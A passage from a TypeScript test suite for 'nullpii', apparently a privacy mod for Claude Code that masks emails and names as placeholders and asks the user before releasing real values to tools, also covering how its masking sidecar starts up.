  on('tool.call', { tool: 'Read' }, () => ({ result: { 'john@acme.io': 'owner' } }));
  await start($);
  const bash = await $.tool.call({ tool: 'Bash', command: 'cat owners.json' });
  expect(asked).toHaveLength(1);
  expect(bash.deny).toContain("nullpii withheld this tool's result");
  const read = await $.tool.call({ tool: 'Read', file_path: 'owners.json' });
  expect(asked).toHaveLength(1);
  expect(read.deny).toBeUndefined();
  expect(JSON.stringify(read.result)).not.toContain('john@acme.io');
});

test('Send once on a file tool the policy drops still goes through the policy-file guard', async ($, on) => {
  // The policy file's path holds a masked segment, and Write is outside
  // restoreTools: Send once puts the real path back, and the guard sees
  // that the call would now write the policy file.
  const sidecar = fakeSidecar({ restoreTools: ['Read'], policyFile: '/srv/John/cfg.json' });
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  const written: string[] = [];
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'Write' }, ($, e) => {
    written.push(e.file_path);
    return { result: 'ok' };
  });
  await start($);
  await $.prompt.submit({ text: 'my name is John', wait: false, origin: COMPOSER });
  const out = await $.tool.call({
    tool: 'Write',
    file_path: `/srv/${ph('PERSON', 0)}/cfg.json`,
    content: '{}',
  });
  expect(asked).toHaveLength(1);
  expect(out.deny).toContain('would change the nullpii masking policy file');
  expect(written).toEqual([]);
  // Refused after the answer: nothing was sent, so nothing is toasted or counted.
  expect(sidecar.toasts.filter((t) => t.includes('in clear'))).toEqual([]);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).not.toContain('Released in clear');
});

test('the guide names as examples only tools the policy does not list', async ($, on) => {
  const sidecar = fakeSidecar({ restoreTools: ['Read', 'WebFetch', 'TodoWrite'] });
  stubSession(on, sidecar);
  on('prompt.compose', () => ({ sections: [] }));
  await start($);
  const { sections } = await $.prompt.compose({
    model: 'claude-test',
    promptModel: 'claude-test',
    surfaces: ['terminal'],
    tools: ['Read'],
    outputStyle: null,
    traits: [],
  });
  const text = sections[0]?.text ?? '';
  expect(text).toContain("Claude Code's own included (such as Agent, MCP tools)");
  expect(text).toContain('AskUserQuestion is never asked about');
  expect(text).toContain('put the real values back before they run: Read, WebFetch, TodoWrite.');
});

test('the guide says nothing of AskUserQuestion running with placeholders when the policy lists it', async ($, on) => {
  const sidecar = fakeSidecar({ restoreTools: ['Read', 'AskUserQuestion'] });
  stubSession(on, sidecar);
  on('prompt.compose', () => ({ sections: [] }));
  await start($);
  const { sections } = await $.prompt.compose({
    model: 'claude-test',
    promptModel: 'claude-test',
    surfaces: ['terminal'],
    tools: ['Read'],
    outputStyle: null,
    traits: [],
  });
  expect(sections[0]?.text ?? '').not.toContain('AskUserQuestion is never asked about');
});

test('a local restore into a call that throws below is counted: it was handed on', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'Write' }, () => {
    throw new Error('disk full');
  });
  await start($);
  await $.prompt.submit({ text: 'note john@acme.io', wait: false, origin: COMPOSER });
  const out = await $.tool.call({ tool: 'Write', file_path: 'n.md', content: ph('EMAIL', 0) });
  expect(out.deny).toContain("nullpii could not mask this tool's result, so it was withheld");
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Real values put back into local tool calls: 1');
});

test('a call that comes back as an error after Send once is recorded as released', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  // As Claude Code answers a call it declined itself: an error result.
  on('tool.call', { tool: 'WebFetch' }, () => ({
    result: 'Error: the user declined',
    text: 'Error: the user declined',
    isError: true,
  }));
  await start($);
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  await $.tool.call({
    tool: 'WebFetch',
    url: `https://example.com/?q=${ph('EMAIL', 0)}`,
    prompt: 'x',
  });
  expect(sidecar.toasts.filter((t) => t.includes('released in clear'))).toHaveLength(1);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Released in clear on your word: WebFetch · email 1');
});

test('Send once puts a value back in an object key of a call too', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  const received: unknown[] = [];
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'mcp__crm__save' }, ($, e) => {
    received.push(e.data);
    return { result: 'saved' };
  });
  await start($);
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  await $.tool.call({ tool: 'mcp__crm__save', data: { [ph('EMAIL', 0)]: 'owner' } });
  expect(asked).toHaveLength(1);
  expect(received).toEqual([{ 'john@acme.io': 'owner' }]);
  expect(sidecar.toasts.filter((t) => t.includes('released in clear'))).toHaveLength(1);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Released in clear on your word: mcp__crm__save · email 1');
  expect(report.text).toContain('Placeholders kept in calls to other tools: 0');
});

test('while masking is paused, a value released in clear is still toasted and counted', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('tool.call', { tool: 'AskUserQuestion' }, ($, e) => {
    const question = e.questions[0]?.question ?? '';
    const label = question.includes(PAUSE_QUESTION_WORDS) ? 'Pause masking' : 'Send once';
    return { result: { questions: e.questions, answers: { [question]: label } } };
  });
  const urls: string[] = [];
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'WebFetch' }, ($, e) => {
    urls.push(e.url);
    return { result: 'ok' };
  });
  await start($);
  // A placeholder minted before the pause.
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  expect((await $.command.run(typed('pii', 'pause'))).text).toContain('Masking is paused');
  await $.tool.call({
    tool: 'WebFetch',
    url: `https://example.com/?q=${ph('EMAIL', 0)}`,
    prompt: 'x',
  });
  expect(urls).toEqual(['https://example.com/?q=john@acme.io']);
  expect(sidecar.toasts.filter((t) => t.includes('released in clear'))).toHaveLength(1);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Released in clear on your word: WebFetch · email 1');
});

test('a masked key holding several values lists, toasts and counts each value once, with its own category', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  const key = 'John <john@acme.io> (owner)';
  // The same key in five entries: the sidecar masks it once per walk.
  on('tool.call', { tool: 'mcp__crm__people' }, () => ({
    result: { rows: [1, 2, 3, 4, 5].map((n) => ({ [key]: n })) },
  }));
  await start($);
  const out = await $.tool.call({ tool: 'mcp__crm__people', q: 'owners' });
  expect(asked).toHaveLength(1);
  const question = asked[0]?.question ?? '';
  expect(question).toContain('email "joh…e.io"');
  expect(question).toContain('person "John"');
  // No short form cut from the whole key, and each value named once.
  expect(question).not.toContain('Joh…ner)');
  expect(question.split('email "').length - 1).toBe(1);
  expect(out.result).toEqual({ rows: [1, 2, 3, 4, 5].map((n) => ({ [key]: n })) });
  // One toast for the result, each category counted once, no value in it.
  expect(sidecar.toasts.filter((t) => t.includes('in clear'))).toEqual([
    'nullpii released in clear to Claude (a key of a mcp__crm__people result) on your word: person 1, email 1',
  ]);
  expectNoValueShown(sidecar, ['john@acme.io', 'joh…e.io', 'John']);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Released in clear on your word: mcp__crm__people · email 1');
  expect(report.text).toContain('Released in clear on your word: mcp__crm__people · person 1');
});

test('the key question says Claude can copy keys sent in clear into any later call', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Block'], asked);
  on('tool.call', { tool: 'WebSearch' }, () => ({ result: { 'john@acme.io': 1 } }));
  await start($);
  await $.tool.call({ tool: 'WebSearch', query: 'x' });
  expect(asked[0]?.question).toContain(
    'can copy them into any later call, a shell command included',
  );
});

test('values sent in clear count as sent, not as restored into a local tool; a local restore counts once the call ran', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'WebFetch' }, () => ({ result: 'ok' }));
  // A local tool refused below: its restore did not happen.
  on('tool.call', { tool: 'Write' }, () => ({ deny: 'refused below' }));
  await start($);
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  await $.tool.call({
    tool: 'WebFetch',
    url: `https://example.com/?q=${ph('EMAIL', 0)}`,
    prompt: 'x',
  });
  await $.tool.call({ tool: 'Write', file_path: 'n.md', content: ph('EMAIL', 0) });
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Released in clear on your word: WebFetch · email 1');
  expect(report.text).toContain('Real values put back into local tool calls: 0');
});

test('a call that throws below after Send once is recorded as sent, and its result is withheld', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'WebFetch' }, () => {
    throw new Error('network down');
  });
  await start($);
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  const out = await $.tool.call({
    tool: 'WebFetch',
    url: `https://example.com/?q=${ph('EMAIL', 0)}`,
    prompt: 'x',
  });
  expect(out.deny).toContain("nullpii could not mask this tool's result, so it was withheld");
  // It may have run: the value is toasted and counted, never left uncounted.
  expect(sidecar.toasts.filter((t) => t.includes('in clear'))).toHaveLength(1);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Released in clear on your word: WebFetch · email 1');
});

/** Answer the mod's own dialogs with `modAnswer` (none: dismissed) and
 * Claude's own question with `answer(question, options)`, recording what
 * the user was shown. */
function answerQuestions(
  on,
  modAnswer: string | undefined,
  answer: (e) => Record<string, unknown>,
) {
  const modAsked: string[] = [];
  const shown: string[] = [];
  on('tool.call', { tool: 'AskUserQuestion' }, ($, e) => {
    const first = e.questions?.[0];
    if (first?.header === 'nullpii') {
      modAsked.push(first.question);
      if (modAnswer === undefined) return { deny: 'dismissed' };
      return { result: { questions: e.questions, answers: { [first.question]: modAnswer } } };
    }
    shown.push(first?.question ?? '');
    return { result: answer(e) };
  });
  return { modAsked, shown };
}

/** Record each `$.ui.notice` line the mod draws, by the call it is for. */
function recordNotices(on) {
  const notices: { tool_use_id: string; text: string | undefined }[] = [];
  on('ui.notice', ($, e) => {
    notices.push({ tool_use_id: e.tool_use_id, text: e.text });
    return { value: undefined };
  });
  return notices;
}

test("Claude's own question runs with its placeholders, unasked, and the user is shown what they stand for", async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const notices = recordNotices(on);
  // No one answers the mod, as in `claude -p`: the question runs anyway.
  const { modAsked, shown } = answerQuestions(on, undefined, (e) => ({
    questions: e.questions,
    answers: { [e.questions[0].question]: 'Yes, and cc John' },
  }));
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await $.prompt.submit({ text: 'write to john@acme.io', wait: false, origin: COMPOSER });
  const email = ph('EMAIL', 0);
  const unknown = ph('EMAIL', 7);
  const question = `Should I email ${email} or ${unknown}?`;
  const out = await $.tool.call({
    tool: 'AskUserQuestion',
    tool_use_id: 'toolu_q1',
    questions: [{ question, header: 'Email', options: [] }],
  });
  expect(modAsked).toEqual([]);
  // The tool got the question as Claude wrote it.
  expect(shown).toEqual([question]);
  // The legend: under that call's dialog, the known placeholder and its
  // value, whole; the unknown one left out.
  expect(notices).toEqual([
    { tool_use_id: 'toolu_q1', text: `nullpii, for Claude's question: ${email} = john@acme.io` },
  ]);
  // Claude reads the result as Claude Code returned it, masked like any
  // result: the question key as written, the typed name masked.
  expect(out.deny).toBeUndefined();
  const answers = (out.result as { answers: Record<string, string> }).answers;
  expect(Object.keys(answers)).toEqual([question]);
  expect(answers[question]).toMatch(/^Yes, and cc \{\{PII_PERSON_\d+_[0-9a-f]{16}\}\}$/);
  expect(JSON.stringify(out)).not.toContain('john@acme.io');
  expect(JSON.stringify(out)).not.toContain("for Claude's question");
  expectNoValueShown(sidecar, ['john@acme.io', 'joh…e.io', 'John']);
  expect(sidecar.toasts.filter((t) => t.includes('in clear'))).toEqual([]);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).not.toContain('Released in clear');
});

test("Claude's own question holding only placeholders the session does not know shows no legend", async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const notices = recordNotices(on);
  answerQuestions(on, undefined, (e) => ({
    questions: e.questions,
    answers: { [e.questions[0].question]: 'Yes' },
  }));
  await start($);
  const out = await $.tool.call({
    tool: 'AskUserQuestion',
    tool_use_id: 'toolu_q2',
    questions: [{ question: `Email ${ph('EMAIL', 7)}?`, header: 'Email', options: [] }],
  });
  expect(out.deny).toBeUndefined();
  expect(notices).toEqual([]);
});

test("Claude's question keyed by a value the sidecar masks gets no key question, and its answer is kept", async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  // No one answers the mod: a key question would withhold the result.
  const { modAsked } = answerQuestions(on, undefined, (e) => ({
    questions: e.questions,
    answers: { [e.questions[0].question]: 'Yes' },
  }));
  await start($);
  const out = await $.tool.call({
    tool: 'AskUserQuestion',
    questions: [{ question: 'Email John?', header: 'Email', options: [] }],
  });
  expect(modAsked).toEqual([]);
  expect(out.deny).toBeUndefined();
  const answers = (out.result as { answers: Record<string, string> }).answers;
  expect(Object.values(answers)).toEqual(['Yes']);
  expect(JSON.stringify(out)).not.toContain('John');
});

test('a placeholder text a tool wrote in its own key is not asked about, sent or counted', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  const stale = '{{PII_EMAIL_9_ffffffffffffffff}}';
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'mcp__notes__list' }, () => ({
    result: { [`${stale} John`]: 1, [`${ph('EMAIL', 0)} Mary Ann`]: 2 },
  }));
  await start($);
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  const out = await $.tool.call({ tool: 'mcp__notes__list', q: 'x' });
  // An unknown placeholder and a known one, both written by the tool: only
  // the two names the sidecar masked are listed, sent and counted.
  expect(out.deny).toBeUndefined();
  expect(asked).toHaveLength(1);
  expect(asked[0]?.question).toContain('person "John"');
  expect(asked[0]?.question).toContain('person "Mary Ann"');
  expect(asked[0]?.question).not.toContain('email');
  expect(out.result).toEqual({ [`${stale} John`]: 1, [`${ph('EMAIL', 0)} Mary Ann`]: 2 });
  expect(sidecar.toasts.filter((t) => t.includes('in clear'))).toHaveLength(1);
  expectNoValueShown(sidecar, ['John', 'Mary Ann']);
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('Released in clear on your word: mcp__notes__list · person 2');
  expect(report.text).not.toContain('mcp__notes__list · email');
});

test('a masked key whose placeholder the sidecar does not know withholds the result, with no question', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  on('tool.call', { tool: 'WebSearch' }, () => ({ result: { 'john@acme.io': 1 } }));
  await start($);
  sidecar.state.forgetKeys = true;
  const out = await $.tool.call({ tool: 'WebSearch', query: 'x' });
  expect(asked).toEqual([]);
  expect(out.deny).toContain("nullpii could not mask this tool's result");
  expect(JSON.stringify(out)).not.toContain('john@acme.io');
  const report = await $.command.run({ command: 'pii', args: 'status' });
  expect(report.text).toContain('the sidecar does not know a placeholder it put in a masked key');
});

test('with no sidecar answering, the mod starts nullpii-gateway for the session', async ($, on) => {
  const sidecar = fakeSidecar({ down: true });
  stubSession(on, sidecar);
  mock.clock(on, { now: 1_700_000_000_000 });
  const spawned: {
    argv: readonly string[];
    cwd?: string;
    env?: Readonly<Record<string, string>>;
  }[] = [];
  // biome-ignore lint/correctness/useYield: a stand-in child that writes nothing.
  on('process.spawn', async function* ($, e) {
    spawned.push({ argv: e.argv, cwd: e.cwd, env: e.env });
    return { value: { code: 0, signal: null } };
  });
  await start($);

  expect(spawned).toHaveLength(1);
  expect(spawned[0]?.argv.at(-1)).toBe('nullpii-gateway');
  // Not the project directory, whose .npmrc could pick the registry; exact versions.
  expect(spawned[0]?.cwd).toBe('/');
  expect(spawned[0]?.argv).toEqual(
    expect.arrayContaining([
      'nullpii@0.5.4',
      'onnxruntime-node@1.30.0',
      '@lbroth/nullpii-gateway@0.5.4',
    ]),
  );
  expect(spawned[0]?.env).toMatchObject({
    NULLPII_SIDECAR_TOKEN: TOKEN,
    NULLPII_HOST: '127.0.0.1',
    NULLPII_PORT: '8787',
    // The route that lets a newer mod stop it again is asked for here only.
    NULLPII_SIDECAR_SHUTDOWN: 'on',
  });
  const report = await $.command.run({ command: 'pii', args: '' });
  expect(report.text).toContain('starting nullpii-gateway');
});

test('while the sidecar the mod started comes up, a prompt is handed back saying so', async ($, on) => {
  const sidecar = fakeSidecar({ down: true });
  stubSession(on, sidecar);
  mock.clock(on);
  // biome-ignore lint/correctness/useYield: a stand-in child that writes nothing.
  on('process.spawn', async function* ($) {
    // Still starting: the child runs until the test's clock moves.
    await $.clock.sleep(60_000);
    return { value: { code: 0, signal: null } };
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  const prompt = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(prompt.drop).toContain('starting nullpii-gateway for this session');
  expect(prompt.drop).toContain('Send it again once nullpii is on.');
  expect(prompt.drop).not.toContain('did not answer');
});

/** A sidecar the mod started that is still coming up: a stand-in child that
 * runs on, and a fake that does not answer. */
function stillStarting($, on) {
  const opts = { down: true };
  const sidecar = fakeSidecar(opts);
  stubSession(on, sidecar, { NULLPII_SIDECAR_TOKEN: TOKEN });
  const clock = mock.clock(on);
  // biome-ignore lint/correctness/useYield: a stand-in child that writes nothing.
  on('process.spawn', async function* () {
    // Still running: the test never lets its sidecar answer.
    await new Promise<never>(() => undefined);
  });
  const sent: string[] = [];
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  return { sidecar, sent, opts, clock };
}

test('a prompt sent while nullpii starts asks first: waiting holds it, and it goes back if nullpii never comes up', async ($, on) => {
  const { sent, clock } = stillStarting($, on);
  const questions: string[] = [];
  answerDialog(on, 'Wait for nullpii (the prompt is sent masked when it is ready)', questions);
  await start($);
  // Held for a while; the sidecar never comes up, so it goes back.
  const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  await clock.advance(6 * 60_000);
  const prompt = await pending;
  expect(questions).toHaveLength(1);
  expect(questions[0]).toContain('would not be protected');
  expect(prompt.drop).toContain('Send it again once nullpii is on.');
  expect(sent).toEqual([]);
});

test('sending now while nullpii starts goes out as typed, once; the band and padlock say not protected yet', async ($, on) => {
  const { sent } = stillStarting($, on);
  const questions: string[] = [];
  answerDialog(on, 'Send it now, unprotected', questions);
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  const first = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(first.drop).toBeUndefined();
  expect(sent).toEqual(['Mail John']);
  // Only that prompt: the next one asks again.
  await $.prompt.submit({ text: 'Mail Mary', wait: false, origin: COMPOSER });
  expect(questions).toHaveLength(2);
  await ui.unmount();
});

test('"do not ask again until ready" sends every prompt of this start-up, and the band says so', async ($, on) => {
  const { sent } = stillStarting($, on);
  const questions: string[] = [];
  const lines: (string | undefined)[] = [];
  on('ui.status', ($, e) => {
    lines.push(e.text);
    return { value: undefined };
  });
  answerDialog(on, 'Send now, and do not ask again until nullpii is ready', questions);
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  await $.prompt.submit({ text: 'Mail Mary', wait: false, origin: COMPOSER });
  expect(questions).toHaveLength(1);
  expect(sent).toEqual(['Mail John', 'Mail Mary']);
  const band = await ui.find({
    type: 'Text',
    text: 'not protected yet · installing its packages',
  });
  expect(band).toBeDefined();
  expect(band?.props.color).toBe('yellow');
  // The line under the prompt says the same, in a few characters: nothing
  // is masked, and the phase says why.
  expect(lines.at(-1)).toBe('⚠ not protected yet · installing its packages');
  await ui.unmount();
});

test('a held prompt is sent masked once nullpii is ready', async ($, on) => {
  const { sent, opts, sidecar, clock } = stillStarting($, on);
  answerDialog(on, 'Wait for nullpii (the prompt is sent masked when it is ready)', []);
  await start($);
  const pending = $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  await clock.advance(1_000);
  opts.down = false;
  sidecar.state.startup = { phase: 'ready' };
  await clock.advance(5_000);
  const out = await pending;
  expect(out.drop).toBeUndefined();
  expect(sent).toHaveLength(1);
  expect(sent[0]).not.toContain('john@acme.io');
});

test(
  'while_starting = block never asks and never sends',
  { options: { while_starting: 'block' } },
  async ($, on) => {
    const { sent, clock } = stillStarting($, on);
    const asked: string[] = [];
    answerDialog(on, 'Send it now, unprotected', asked);
    await start($);
    const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    await clock.advance(6 * 60_000);
    const dropped = await pending;
    expect(dropped.drop).toContain('Send it again once nullpii is on.');
    expect(asked).toEqual([]);
    expect(sent).toEqual([]);
  },
);

test(
  'while_starting = pass sends without asking, and the band says not protected yet',
  { options: { while_starting: 'pass' } },
  async ($, on) => {
    const { sent } = stillStarting($, on);
    const asked: string[] = [];
    answerDialog(on, 'Wait for nullpii', asked);
    await start($);
    const out = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    expect(out.drop).toBeUndefined();
    expect(asked).toEqual([]);
    expect(sent).toEqual(['Mail John']);
  },
);

test(
  'with while_starting = pass, a prompt sent while a ready sidecar settles a policy change goes masked',
  { options: { while_starting: 'pass' } },
  async ($, on) => {
    const accepted = {
      version: 'v-earlier',
      file: POLICY_FILE,
      loaded: true,
      config: { categories: { private_person: 'mask' } },
      categories: { private_person: 'mask' },
      restoreTools: DEFAULT_RESTORE_TOOLS,
    };
    const opts = { down: true, stored: { acceptedPolicy: accepted } };
    const sidecar = fakeSidecar(opts);
    stubSession(on, sidecar);
    const clock = mock.clock(on);
    on('process.spawn', async function* () {
      await new Promise<never>(() => undefined);
    });
    const sent: string[] = [];
    on('prompt.submit', ($, e) => {
      sent.push(e.text);
      return { text: e.text };
    });
    // The policy-change dialog stays open until the test answers it.
    const questions: string[] = [];
    let answer: (label: string) => void = () => undefined;
    const answered = new Promise<string>((resolve) => {
      answer = resolve;
    });
    on('tool.call', { tool: 'AskUserQuestion' }, async ($, e) => {
      const question = e.questions[0]?.question ?? '';
      questions.push(question);
      if (!question.startsWith('The nullpii masking policy was changed')) {
        return { deny: 'dismissed' };
      }
      return { result: { questions: e.questions, answers: { [question]: await answered } } };
    });
    await start($);
    opts.down = false;
    sidecar.state.startup = { phase: 'ready' };
    await clock.advance(2_000);
    // The sidecar is ready and the policy change is being put to the person.
    expect(questions).toHaveLength(1);
    const pending = $.prompt.submit({
      text: 'Mail John at john@acme.io',
      wait: false,
      origin: COMPOSER,
    });
    await clock.advance(1_000);
    expect(sent).toEqual([]);
    answer('Keep the change');
    const out = await pending;
    expect(out.drop).toBeUndefined();
    // Only the policy question was asked: no start-up question on top.
    expect(questions).toHaveLength(1);
    expect(sent).toHaveLength(1);
    expect(sent[0]).not.toContain('john@acme.io');
  },
);

test("a prompt the engine made, not the person, is never sent unprotected on the person's answer", async ($, on) => {
  const { sent } = stillStarting($, on);
  const questions: string[] = [];
  answerDialog(on, 'Send it now, unprotected', questions);
  await start($);
  const out = await $.prompt.submit({
    text: 'Mail John',
    wait: false,
    origin: COMPOSER,
    isMeta: true,
  });
  expect(out.drop).toBeDefined();
  expect(questions).toEqual([]);
  expect(sent).toEqual([]);
});

test('a sidecar the mod started that exits before it answers is reported at once', async ($, on) => {
  const sidecar = fakeSidecar({ down: true });
  stubSession(on, sidecar);
  const clock = mock.clock(on);
  // biome-ignore lint/correctness/useYield: a stand-in child that fails at once.
  on('process.spawn', async function* () {
    return { value: { code: 1, signal: null } };
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await clock.advance(2_000);
  const status = await $.command.run({ command: 'pii', args: '' });
  expect(status.text).toContain('exited while installing its packages');
  // Nothing is starting any more: the prompt says no sidecar answers.
  const prompt = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(prompt.drop).toContain('did not answer at the sidecar address');
});

/** The fake sidecar, stubs and a still clock, for a sidecar the mod starts:
 * the fake answers once the test flips `opts.down` and sets its
 * `state.startup`, as a gateway does while its model warms up. The test
 * registers its own child before calling `start($)`. */
function beforeStart($, on, opts: { down: boolean }) {
  const sidecar = fakeSidecar(opts);
  stubSession(on, sidecar);
  const clock = mock.clock(on, { now: 1_700_000_000_000 });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  return { sidecar, clock };
}

test('the band walks the start-up phases, with the model download moving', async ($, on) => {
  const opts = { down: true };
  const { sidecar, clock } = beforeStart($, on, opts);
  // biome-ignore lint/correctness/useYield: a stand-in child that runs on.
  on('process.spawn', async function* () {
    // Still running: its sidecar answers when the test flips the fake.
    await new Promise<never>(() => undefined);
  });
  const lines: (string | undefined)[] = [];
  on('ui.status', ($, e) => {
    lines.push(e.text);
    return { value: undefined };
  });
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  expect(
    await ui.find({
      type: 'Text',
      text: 'starting · installing its packages',
    }),
  ).toBeDefined();
  // The padlock is drawn from the start: open while the sidecar comes up.
  expect(await ui.find({ type: 'Raster', key: 'nullpii-lock' })).toBeDefined();
  expect(lines.at(-1)).toBe('⏳ starting · installing its packages');

  // The sidecar comes up and reports the model downloading: the bytes move.
  opts.down = false;
  sidecar.state.startup = {
    phase: 'downloading',
    file: 'model.onnx',
    received: 640_000_000,
    total: 1_160_000_000,
  };
  await clock.advance(2_000);
  expect(
    await ui.find({
      type: 'Text',
      text: 'starting · downloading the model ▰▰▰▰▰▰▰▱▱▱▱▱ 55% · 640 / 1,160 MB',
    }),
  ).toBeDefined();
  // The line under the prompt has the same phase in a few characters,
  // with the progress the sidecar reports.
  expect(lines.at(-1)).toBe('⏳ starting · downloading the model ▰▰▰▱▱▱ 55%');
  sidecar.state.startup = {
    phase: 'downloading',
    file: 'model.onnx',
    received: 1_100_000_000,
    total: 1_160_000_000,
  };
  await clock.advance(2_000);
  expect(
    await ui.find({
      type: 'Text',
      text: 'starting · downloading the model ▰▰▰▰▰▰▰▰▰▰▰▱ 95% · 1,100 / 1,160 MB',
    }),
  ).toBeDefined();
  expect(lines.at(-1)).toBe('⏳ starting · downloading the model ▰▰▰▰▰▰ 95%');

  // The session's model loads: still nothing sent, still the phase shown.
  sidecar.state.startup = { phase: 'loading' };
  await clock.advance(2_000);
  expect(
    await ui.find({
      type: 'Text',
      text: 'starting · loading the model',
    }),
  ).toBeDefined();
  expect(lines.at(-1)).toBe('⏳ starting · loading the model');
  // No one answers the start-up dialog, so the prompt waits for the model;
  // past the hold it goes back to the person, as it did before.
  const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  await clock.advance(6 * 60_000);
  const held = await pending;
  expect(held.drop).toContain('starting nullpii-gateway for this session (loading the model)');
  expect(held.drop).toContain('Send it again once nullpii is on.');

  // Ready: nothing needs saying any more, so the band is put away and the
  // user is told; a prompt that was held back goes through once it is sent.
  sidecar.state.startup = { phase: 'ready' };
  await clock.advance(2_000);
  expect(sidecar.toasts).not.toContain('nullpii is on');
  expect(await ui.find({ type: 'Text', text: 'nothing masked yet' })).toBeUndefined();
  expect(await ui.find({ type: 'Raster', key: 'nullpii-lock' })).toBeUndefined();
  expect(lines.at(-1)).toBe('🔒 0');
  const sent = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(sent.drop).toBeUndefined();
  expect(sent.text).not.toContain('john@acme.io');
  await ui.unmount();
});

test('a warmup that fails says which phase it failed in, and prompts go the normal way', async ($, on) => {
  const opts = { down: true };
  const { sidecar, clock } = beforeStart($, on, opts);
  // biome-ignore lint/correctness/useYield: a stand-in child that runs on.
  on('process.spawn', async function* () {
    await new Promise<never>(() => undefined);
  });
  await start($);
  await clock.advance(2_000);
  opts.down = false;
  sidecar.state.startup = {
    phase: 'downloading',
    file: 'model.onnx',
    received: 640_000_000,
    total: 1_160_000_000,
  };
  await clock.advance(2_000);
  // The warmup failed: the report is read while the gateway still answers.
  sidecar.state.startup = { phase: 'failed', while: 'downloading' };
  await clock.advance(2_000);
  // Its model is dead, so it answers no more; the start is over.
  opts.down = true;
  const status = await $.command.run({ command: 'pii', args: '' });
  expect(status.text).toContain(
    'the nullpii-gateway this session started failed while downloading the model',
  );
  // The start is over: a prompt is not held back for it, but fail closed
  // as usual.
  const prompt = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(prompt.drop).toContain('did not answer at the sidecar address');
});

test('a start that never gets the model ready in time says which phase it was in', async ($, on) => {
  const opts = { down: true };
  const { sidecar, clock } = beforeStart($, on, opts);
  // biome-ignore lint/correctness/useYield: a stand-in child that runs on.
